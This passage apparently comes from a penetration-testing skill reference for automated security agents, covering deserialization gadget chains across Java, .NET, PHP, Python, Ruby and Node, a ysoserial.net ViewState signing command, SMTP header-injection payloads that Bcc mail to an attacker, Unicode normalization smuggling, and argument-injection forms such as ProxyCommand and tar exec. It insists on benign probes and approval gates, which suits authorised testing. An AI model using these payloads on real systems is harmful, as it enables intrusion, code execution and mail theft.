| Hibernate1 / Hibernate2 | hibernate-core | RCE | lib-gated |
| ROME | rome (RSS/Atom) | RCE (ToStringBean -> TemplatesImpl) | lib-gated |
| C3P0 | c3p0 + mchange-commons | remote class-load -> RCE (needs egress) | lib + egress |
| MozillaRhino1/2 | rhino (js.jar) | RCE | lib-gated |
| Clojure / BeanShell1 | clojure / bsh | RCE | lib-gated |
| Vaadin1 / Wicket1 | vaadin-server / wicket-util | RCE | lib-gated |
| Myfaces1/2, JBossInterceptors1, JavassistWeld1 | myfaces / javassist(+jboss/weld) | RCE | lib-gated |
| JSON1 | json-lib + spring/commons mix | RCE | lib-gated |
| FileUpload1 | commons-fileupload | file WRITE only (no exec) | lib-gated |

Non-`ObjectInputStream` Java deserializers share the benign-first rule (OOB callback before any gadget):
```
XMLDecoder.readObject()                      # <java><object class=...> executes on parse
XStream.fromXML()   (<= 1.4.6 default)       # polymorphic type instantiation
SnakeYAML yaml.load (no SafeConstructor)     # !!javax.script.ScriptEngineManager -> marshalsec payloads
Jackson @JsonTypeInfo / enableDefaultTyping  # "@class"/"@type" polymorphic -> gadget bean
Kryo / Hessian / Burlap / readUnshared()     # same readObject-class exposure
```
Audit/decode tools (net-new to the ysoserial+marshalsec line): GadgetProbe + Java-Deserialization-Scanner
(Burp), SerializationDumper (render a stream WITHOUT executing), GadgetInspector (find app-specific chains).

---
## Extended arsenal — .NET formatter x gadget matrix + ViewState signing workflow

Benign-first = a type-resolver differential / URI-typed OOB (above), never a gadget. The matrix maps which
ysoserial.net gadget a given formatter accepts, so you catalogue the *reachable* chain honestly.
| formatter / serializer | fingerprint | gadgets that apply (ysoserial.net) |
|---|---|---|
| BinaryFormatter | `AAEAAAD/////` | TypeConfuseDelegate, TextFormattingRunProperties, DataSet, PSObject, ActivitySurrogateSelector |
| LosFormatter / ObjectStateFormatter (ViewState) | `__VIEWSTATE=` | TypeConfuseDelegate, TextFormattingRunProperties, ActivitySurrogateSelector |
| SoapFormatter / NetDataContractSerializer | SOAP XML / clr-namespace | TypeConfuseDelegate, DataSet, PSObject |
| Json.NET (TypeNameHandling != None) | `"$type":` | ObjectDataProvider (+ExpandedWrapper), WindowsIdentity, RolePrincipal |
| JavaScriptSerializer (+SimpleTypeResolver) | `"__type":` | ObjectDataProvider, WindowsIdentity |
| DataContractSerializer / typed XmlSerializer | `i:type=` | ExpandedWrapper + ObjectDataProvider |
| FastJSON / fsPickler | `"$types"` / binary | type-confusion gadget per lib |

ViewState (`__VIEWSTATE`) exploitation ladder — the first state that holds decides the approach:
```
# 1. MAC disabled (enableViewStateMac=false, legacy):  deserialize directly, no key needed.
# 2. machineKey KNOWN (leaked web.config / default key):  sign (+optionally encrypt) so the server accepts it:
ysoserial.net -p ViewState -g <gadget> -c "<benign>" \
   --generator=<__VIEWSTATEGENERATOR> \
   --validationkey=<hex> --validationalg=SHA256 \
   --decryptionkey=<hex> --decryptionalg=AES         # drop --decryption* when the blob is unencrypted
# 3. machineKey UNKNOWN: offline-recover the key against the signed blob (blacklist3r / viewgen) FIRST.
#    __VIEWSTATEGENERATOR pins the page; a wrong key -> 500 "ViewState MAC failed" (safe signal, NOT a hit).
```
ysoserial.net core flags: `-g/--gadget  -f/--formatter  -c/--command  -o (base64|raw)  -t/--test (run the
chain LOCALLY)  -p/--plugin (ViewState|DotNetNuke|SharePoint|Altserialization|Resx)  --minify  --raf (filter-safe
gadgets only)`. All RCE gadgets APPROVAL-GATED; `-t` proves the chain offline — never fire blind at a target.

---
## Extended arsenal — PHP POP-chain construction + phar structure + framework chains

A POP (property-oriented programming) chain reuses classes ALREADY autoloadable — no new code, just
attacker-chosen property values steering one method call into the next.
```
# Anatomy:
#   KICK-OFF (fires automatically on unserialize, no app call needed):
#     __destruct   (object freed at request end)      __wakeup   (runs right after unserialize)
#     __unserialize(array)  -> TAKES PRECEDENCE over __wakeup when both are defined (PHP 7.4+)
#   PROPAGATION (reached because the kick-off touches a controlled property):
#     __toString  (property used in string context: echo/concat/strval)
#     __call / __get / __set / __invoke  (missing method / property access / object-as-function)
#   SINK: the terminal gadget doing file_put_contents / system / include / SQL.
# Fill EVERY intermediate property in the blob so each magic method lands on the next gadget.
# autoload-as-gadget: a class NAME from the blob hits spl_autoload_register's resolver (underscores->path),
#   so a chosen .php can be required. Revive a "loader" object (pulls a vendor autoloader) BEFORE the gadget
#   object in the same array — objects revive in array order.
```
phar:// deserialization (object injection with NO visible unserialize() call):
```
# ANY filesystem/stream function opening a phar:// path unserializes the archive metadata (PHP < 8.0):
file_exists  fopen  file_get_contents  getimagesize  is_file/is_dir  stat  filemtime  md5_file  copy  unlink  hash_file
# Phar layout:  stub (<?php __HALT_COMPILER(); )  +  manifest  +  SERIALIZED metadata (the gadget obj)  +  signature
#   build with phar.readonly=0, rename to .png/.jpg (prepend GIF89a magic so upload type checks pass), then:
#   ...('phar://uploaded.png/x')     # the metadata object's kick-off magic method fires the chain
```
Benign proof stays the SoapClient/Guzzle SSRF-on-deserialize OOB (above). phpggc weaponizes chains —
APPROVAL-GATED; catalogue only:
```
phpggc -l            # list every chain available for installed-framework classes
phpggc -i <chain>    # show a chain's gadget info / required params
# Chain families seen: Guzzle/FW* (FileCookieJar file-write), Monolog/RCE*, Laravel/RCE*, Symfony/RCE*,
#   Doctrine/*, WordPress/*, Drupal/*, Magento/*, CodeIgniter4/*, Yii2/*, SwiftMailer/*, ThinkPHP/*,
#   Phalcon/*, Slim/*, Dompdf/* .  Categories: RCE / FileWrite / FileDelete / SQLi / Info.
```
Detection note: `unserialize($x, ['allowed_classes'=>false])` (PHP 7+) neutralizes object injection — present
AND on PHP >= 7 (not silently ignored) means objects can't instantiate (markers may still echo = not exploitable).

---
## Extended arsenal — Python YAML tag + loader matrix, pickle opcodes, model files

(DNS-only YAML/pickle probes are above — do NOT re-fire; this is the tag/loader/opcode reference to pick one.)
```
# YAML tag semantics (why each is dangerous):
!!python/object/apply:mod.func [args]   # calls func(*args)              <- benign DNS probe rides this
!!python/object/new:mod.Class [args]    # Class.__new__ (+__setstate__)  <- the post-5.1 FullLoader bypass
!!python/object:mod.Class {state}       # instantiate + set __dict__ / __setstate__
!!python/name:mod.attr                  # resolves a named global (eval/exec/...) for a later apply
!!python/module:mod                     # imports a module
!!python/tuple [..]                     # tuple (benign building block)
```
| loader / API | safe? | note |
|---|---|---|
| `BaseLoader` / `SafeLoader` / `yaml.safe_load` | SAFE | python tags -> ConstructorError (unless app registers a constructor) |
| `FullLoader` / `yaml.full_load` | partial | blocks arbitrary tags now; **5.1–5.3.1 bypass via `object/new`**; default for bare `yaml.load` since 5.1 |
| `UnsafeLoader` / `Loader` / `yaml.unsafe_load` | UNSAFE | full object/function revival = RCE sink |
| bare `yaml.load(x)` (no Loader, < 5.1) | UNSAFE | historic default = full loader |
```
# pickle opcodes an auditor flags WITHOUT executing (fickling / picklescan):
GLOBAL (c)   STACK_GLOBAL (\x93)   REDUCE (R)   INST (i)   OBJ (o)   NEWOBJ (\x81)   BUILD (b)
#   REDUCE + GLOBAL/STACK_GLOBAL pointing at os/subprocess/builtins == the exec primitive.
```
Model-file deserialization (cross-ref `ai-supply-chain`): the load call unpickles BEFORE inference —
```
.pkl .joblib .npy(allow_pickle=True)   torch.load (.pt/.pth/.bin/.ckpt)   keras .h5/.keras (Lambda layer)
# Benign check: scan opcodes (picklescan/fickling) OR load in a sandbox with an OOB-DNS __reduce__ marker.
# Safe-by-design alternative to flag as the fix: safetensors (no code) / torch.load(weights_only=True).
```

---
## Extended arsenal — Ruby Marshal/YAML universal gadget + per-library kick-off

No target gem required: the universal chains are assembled from RubyGems/stdlib classes shipped with Ruby, so
`Marshal.load` / `YAML.load`(Psych) of attacker data is RCE-feasible on a stock interpreter.
```
# Universal Marshal chain (Ruby ~2.x):  Gem::StubSpecification -> Gem::Source::SpecificFile ->
#   Gem::DependencyList -> Gem::Requirement   (terminates in a Kernel/system call).
# Ruby 3.3–4.0 variant:  Gem::SpecFetcher + forged Time + Gem::URI::Generic +
#   Gem::RequestSet::Lockfile + Gem::StubSpecification (+ Gem::Specification.load).
# Oj JSON chain:  URI::HTTP -> Gem::Resolver::SpecSpecification / Gem::Resolver::GitSpecification.
```
| library | deserialize entry the gadget rides | marker |
|---|---|---|
| Marshal | `_load` | `\x04\x08` header / base64 `BAg` |
| Psych (YAML) | `init_with` / `hash` | `--- !ruby/object:` |
| Oj (JSON, mode:object) | `hash` | `{"^o":"Class"...}` / `^t` |
| Ox (XML) | `hash` | `<o c="Class">` |
| JSON (custom) | `json_create` | `{"json_class":"Class"}` |
```
# Fingerprints beyond the header: a blob naming Gem:: classes; HTTPS egress during load;
#   artifacts under /tmp/quick/Marshal.4.8/ . Benign proof = OOB egress on load (no gem required).
# Other Ruby sinks: obj.send(user_input); the `_json` param -> Oj object mode; Bootsnap cache poisoning.
# Audit (no fire): CodeQL ruby unsafe-deserialization queries.
```

---
## Extended arsenal — Node.js revival sinks + prototype-pollution -> RCE crossover

(node-serialize `_$$ND_FUNC$$_` IIFE is above — benign DNS form only.)
```
# funcster:   {"__js_function":"function(){...}"}  -> revived in a fresh module scope;
#   escape it with  this.constructor.constructor('return process')()  to regain global/require.
# serialize-javascript:  SERIALIZE-only, but code that revives it with eval() turns it into a sink.
# cryo / serialize-to-js:  same function-revival class -> benign DNS IIFE proof, child_process = gated.
# Implicit triggers (a revived object runs these with no explicit call):
#   toString   valueOf   toJSON   then  (a "thenable" that gets awaited -> its then() fires).
```
Prototype-pollution crossover (cross-ref `prototype-pollution` + `ssti`): a merge/clone sink that writes
`__proto__` can reach RCE by polluting options a later API reads — catalogue the gadget, prove pollution on a
FRESH object first, then a benign DNS, before any exec:
```
# child_process: pollute  shell / env (NODE_OPTIONS=--require=/path) / argv0  read by spawn/exec defaults.
# templating:    pollute lodash.template / EJS / Pug / Handlebars compile options -> injected source -> RCE.
# Proof ladder:  ({}).polluted === <set>   ->   DNS OOB   ->   (gated) command.
```

---
## Extended arsenal — deserialization detection-first feasibility matrix

Extends the all-classes cheatsheet above with a per-FORMAT feasibility rating. Always: fingerprint ->
benign OOB probe (DNS/SSRF/TCP, no exec) -> only THEN catalogue the gadget family + honest feasibility.
Feasibility legend: **Self** = gadget self-contained in runtime/stdlib (RCE-feasible out of the box);
**Lib** = needs a specific dependency on the classpath; **Cfg** = needs a config state (MAC off / known key /
unsafe loader). Report High only with exec evidence; else "deserialization of untrusted data (RCE-<rating>)".
| format | fingerprint | benign OOB probe (no exec) | gadget family | RCE feasibility |
|---|---|---|---|---|
| Java ser | `rO0`/`aced`/`H4sIA` | URLDNS (DNS) / JRMPClient (TCP) | CC/Spring/ROME/… | Lib (Jdk7u21 = Self on <= 7u21) |
| Java JNDI str | `${jndi:...}` | `dns://` / `ldap://` callback | remote class-load | Cfg (egress + lookup enabled) |
| .NET BinaryFormatter | `AAEAAAD/////` | type-resolver differential | TypeConfuseDelegate | Self |
| .NET ViewState | `__VIEWSTATE=` | MAC-failure vs accept diff | ViewState gadget | Cfg (MAC off / known machineKey) |
| .NET Json.NET | `"$type":` | forced type-load / URI OOB | ObjectDataProvider | Cfg (TypeNameHandling != None) |
| PHP object | `O:` / `a:` | SoapClient SSRF (HTTP) | phpggc framework chain | Lib (framework gadget present) |
| PHP phar | `phar://` + file op | SoapClient metadata SSRF | phpggc chain | Lib + file-op sink |
| Python pickle | `gASV` / `.pkl` / `.pt` | `__reduce__` socket DNS | `__reduce__` (built-in) | Self |
| Python YAML | `!!python/` tag | `apply:socket.gethostbyname` | object/new / apply | Cfg (Full/Unsafe loader) |
| Ruby Marshal | `\x04\x08` / `BAg` | egress on load | Gem:: universal chain | Self (stock interpreter) |
| Node func-revival | `_$$ND_FUNC$$_`/`__js_function` | DNS-lookup IIFE | IIFE / proto-pollution | Self / Cfg (pollution sink) |

---
## Extended arsenal — SMTP / email header injection

# When a user-controlled value (From / Subject / Name / email) is concatenated into a generated email WITHOUT
# stripping CR/LF, injected `\r\n` splits the header block and lets you add or override headers — or break into
# the body. The benign proof is an attacker-added `Bcc:` to a mailbox YOU control (receive a copy of outbound
# mail) or an overridden `Reply-To`; never spoof mail to third parties. Keep volume to a single confirming send.

### Payloads (land in a user-controlled From / Subject / Name / email field)
```
victim@t.example%0aBcc:attacker@TOKEN.oob.example                      # LF only — common where the app pre-strips CR
victim@t.example%0d%0aBcc:attacker@TOKEN.oob.example                   # full CRLF
victim@t.example%0aReply-To:attacker@TOKEN.oob.example                 # redirect replies to the attacker
victim@t.example%0aContent-Type:text/html%0d%0a%0d%0a<h1>phish</h1>    # force an HTML body (blank line ends headers)
victim@t.example%0aSubject:Overwritten                                 # override a server-set header
"name\r\nBcc: attacker@TOKEN.oob.example"                              # raw CRLF where a quoted display-name is parsed
```
- **BCC exfil (primary benign proof):** inject `%0aBcc:<your-mailbox>` → you receive a COPY of the outbound mail.
  High-value when the mail carries a secret: password-reset link / token, invoice, invite, or a magic-link login.
- **Reply-To spoof:** victim replies land in the attacker's mailbox (phishing-friendly, no body change needed).
- **Injected `Content-Type: text/html`** (then a blank line) → the mail renders attacker HTML = in-mail phish.
- **MIME-boundary break:** inject a boundary delimiter / extra `Content-Type: multipart/...` to split the MIME
  tree and attach arbitrary content past the template's intended parts.

### Where to test (anywhere a name/email is echoed into a generated email)
# - account **signup** (welcome / verification mail) · **"Contact Us"** / feedback form · **"Invite a friend"** /
#   team-invite · **password reset** (the reset link itself is the prize) · newsletter subscribe · order/invoice email.
# Procedure: submit the payload in the field, then CHECK the attacker mailbox for the copy / the altered header.

### Encoding & confirmation notes
- Carrier matters: a header value reflected into an email uses `%0d%0a` on the wire; a JSON/form field may need the
  raw bytes or `\r\n` depending on how the app decodes it — try LF-only first (many apps strip CR but not LF).
- Benign-proof = the attacker-controlled `Bcc`/`Reply-To` actually took effect (copy received / reply redirected),
  with the recipient under test and secrets redacted. No mail to uninvolved third parties; one confirming send.
- This is a CRLF-into-SMTP sink — de-dupe with the HTTP CRLF / `parameter-pollution` surface; the finding here is
  the EMAIL header manipulation + its impact (secret-mail exfil / phish), not a generic header split.

---
## Extended arsenal — Validate-before-normalize (Unicode normalization smuggling)

# Root cause = ORDER OF OPERATIONS, not a WAF gap: input is VALIDATED as safe, then a LATER stage NFKC/NFKD
# normalizes (or case-maps) it into dangerous ASCII the validator never saw. The payload passes the filter as a
# benign Unicode string and only becomes a metachar/keyword AFTER the check. Generalizes well BEYOND WAF bypass:
# any sink reached through a normalize-after-validate pipeline is in scope (XSS/SQLi/SSTI/path/LDAP/cmd/header).

## Normalization pairs (the char passes validation; its NFKC/NFKD form arms the sink)
| send (benign Unicode) | normalizes to | arms |
|---|---|---|
| `＄` U+FF04 fullwidth dollar | `$` | `${...}` SSTI / shell var |
| `｛` `｝` U+FF5B/FF5D · `＜` `＞` U+FF1C/FF1E | `{` `}` · `<` `>` | `{{...}}` SSTI · `<script>` XSS |
| `＇` U+FF07 · `＂` U+FF02 | `'` · `"` | SQLi / attribute breakout |
| `／` U+FF0F · `．` U+FF0E · `＼` U+FF3C | `/` · `.` · `\` | `../` path traversal |
| `ﬀ` U+FB00 · `ﬁ` U+FB01 (ligatures) | `ff` · `fi` | reconstruct a blocked keyword (`e` + `ﬀ` ... ) |
| `ı` U+0131 dotless-i (uppercases to `I`) · `ſ` U+017F long-s | case-maps to `I` / `s` | keyword smuggling through a case-fold (`admın` -> `ADMIN`) |
| `⁄` U+2044 fraction slash · fullwidth/mathematical alphanumerics (`𝐬𝐜𝐫𝐢𝐩𝐭`) | ASCII equivalents | selector/keyword smuggling after NFKC |

## Benign canary methodology (prove the pipeline normalizes BEFORE arming a live metachar)
1. **Fingerprint the transform first with an inert sentinel** — send a fullwidth-letter marker that normalizes to
   a recognizable ASCII token and carries NO metachar: `ＱＱＱ` (U+FF31 x3) -> `QQQ`. Submit it where input is
   validated, then observe the SINK — reflected HTML, the stored value on read-back, a log line, the DB value,
   a generated filename/email. If `QQQ` (ASCII) surfaces where you sent `ＱＱＱ` (fullwidth), a normalize step
   runs downstream of validation = the pipeline is smuggling-capable.
2. **Then send a single normalizing metachar as a canary** (not a full exploit): e.g. `＇` where a `'` is
   rejected, or `＄{7*7}` where `${` is filtered. Observe only whether the SINK received the NORMALIZED form
   (a `'` now live in the SQL/HTML context, a `$`/`{{` now live in the template context) — the differential is
   the proof the validator and the sink disagree on the byte.
3. **Case-map variant:** send `ı`/`ſ`/`İ` into a field the app `.upper()`/`.lower()`-folds for an allow/deny
   decision; confirm the folded form (`I`/`s`) lands in the compared value (`admın` passing an `== "admin"`
   check after an uppercase round-trip).
4. **Only after the canary confirms the disagreement**, hand off to the owning sink's confirmation + escalation:
   the smuggled `'`/`${`/`../` is still an SQLi / SSTI / path-traversal / XSS finding — route to that class and
   prove it with THAT class's benign oracle. This section is the *carrier*, not a new vuln class.

## Notes
- Applies at ANY normalize-after-validate boundary: an edge validator/WAF that checks raw bytes but a backend
  that NFKC-normalizes; a gateway that allow-lists ASCII but a template/ORM/path layer that folds Unicode; a
  username/email check that precedes a case-fold. De-dupe with the `waf-bypass` skill (which owns the pure-WAF
  evasion angle) — the finding HERE is the validate-before-normalize ordering flaw reaching a real sink.
- Try NFKC first (the common web default), then NFKD, then case-folding; combine with the existing per-sink
  encoding tricks (URL/double-URL/hex) when a byte is stripped at one layer but normalized at the next.
- Benign discipline: sentinel-first (`QQQ`), one normalizing canary char, redact, confirm the disagreement — do
  not weaponize until the owning sink's agent runs its approved, benign proof.

---
## Extended arsenal — Argument / flag injection (shell-LESS argv — no metacharacters)

# Root cause = user input becomes a direct argv TOKEN of a binary the app spawns WITHOUT a shell (execve / an
# array-form spawn: `subprocess.run([...])`, `Process.spawn([...])`, Go `exec.Command`, `child_process.execFile`).
# There is NO shell, so `;` `|` `` ` `` `$()` `&&` do NOTHING — classic command-injection probes come back clean and
# the sink is wrongly cleared. BUT if the value lands at the START of an argument (or the app forgot the `--`
# end-of-options separator), an injected `-`/`--flag` is parsed as an OPTION to that binary — turning a benign
# "run git/curl/convert on user input" feature into arbitrary file read/write, SSRF, or RCE. This is the
# "within an argument" context command-injection names; when no metachar fires but a `-`-prefixed token changes
# behaviour, it is FLAG injection, a distinct detection path — not a dead end.

## Detection differs from shell cmdi — look for the FLAG's side effect, not a shell exec
- The tell is the **`--` separator**: a sink that puts `--` before the user token is hardened; one that doesn't (or
  interpolates the value as the first arg) is a candidate. You cannot see the argv from outside, so PROBE: inject a
  harmless option and watch for its *effect* (a file appears, an OOB fetch fires, a timing/err differential, an
  "unknown option"/usage error that proves the token was parsed as a flag rather than data).
- A bare leading `-`/`--` that flips the response (error vs normal) already proves the value is option-parsed.

## Per-binary benign gadgets (prove parse + a harmless side effect; detonation stays approval-gated)
| binary (common sink) | benign probe flag | benign proof (no RCE) | weaponized form → approval-gate |
|---|---|---|---|
| `git clone/fetch/ls-remote` (repo import) | `--upload-pack=` → OOB, or `-o<scratch>/mark` | OOB hit from target egress / marker file written | `--upload-pack='sh -c ...'`, `ext::sh -c` |
| `tar` (extract/create) | `--checkpoint=1 --checkpoint-action=touch=<scratch>/mark` | marker file written, no exec | `--checkpoint-action=exec=...`, `--to-command=` |
| `curl` / `wget` (fetch URL) | `-o <scratch>/mark` / `--output` ; `-K /dev/null` | marker written / no-op config proves parse | read-config of a secret path, write over a real file |
| ImageMagick `convert` (avatar/thumb) | `-write info:` / a scratch marker | marker written | `-write`/`msl:`/`ephemeral:` to a live path, delegate RCE |
| `ssh` / `scp` (remote op) | `-F /dev/null` / `-o` benign | parse/err differential | `-oProxyCommand=...` → command exec |
| `find` (search) | `-maxdepth 0` benign flag | differential proves parse | `-exec <cmd> {} ;` |
| `mysql` / `psql` client | `--help`-class benign flag | usage/err differential | `--init-command=`, `-e <sql>` |
| `sendmail` | — (read-only check only) | — | `-X<logfile>` arbitrary-path log write |

## Benign methodology
1. **Confirm option-parsing first** — inject a single harmless leading flag (`--help`, `-V`, a benign `-o`/`-F`) and
   diff the response vs the raw value. An "unknown option" / usage / behaviour change = the value is argv, not data.
2. **Then one benign side-effect probe** — write a marker to the session SCRATCH dir, or trigger an OOB fetch
   (`--upload-pack=`/`ProxyCommand` to YOUR collaborator), or a timing flag. The marker/OOB is the proof the flag
   took effect. Keep it to one confirming artifact; redact; clean up any file written.
3. **Escalation to RCE/file-overwrite is the same bar as command-injection** — route through `_contract/roe-gate.md`
   + approval; never run `--to-command`/`-exec`/`ProxyCommand`/`-write`-to-live-path with a real payload unapproved.

## Routing / discipline
- This is a `command-injection` finding (sink: `os_command`, `context: argument-flag-injection`) when it reaches OS
  exec; record it in `command_tests.jsonl` with the injected flag + its observed effect, not a shell payload.
- A flag that yields **file READ** without exec (`-K`, `-F`, `curl file://`) may be a `path-traversal-lfi` finding;
  a flag that yields **outbound fetch** (`--upload-pack`, `ProxyCommand`) may be `ssrf-*` — classify by the effect
  actually proven, de-dupe, don't double-claim. The distinguishing feature vs classic cmdi: NO shell metachar is
  involved — the `-`/`--` token alone carries the exploit.
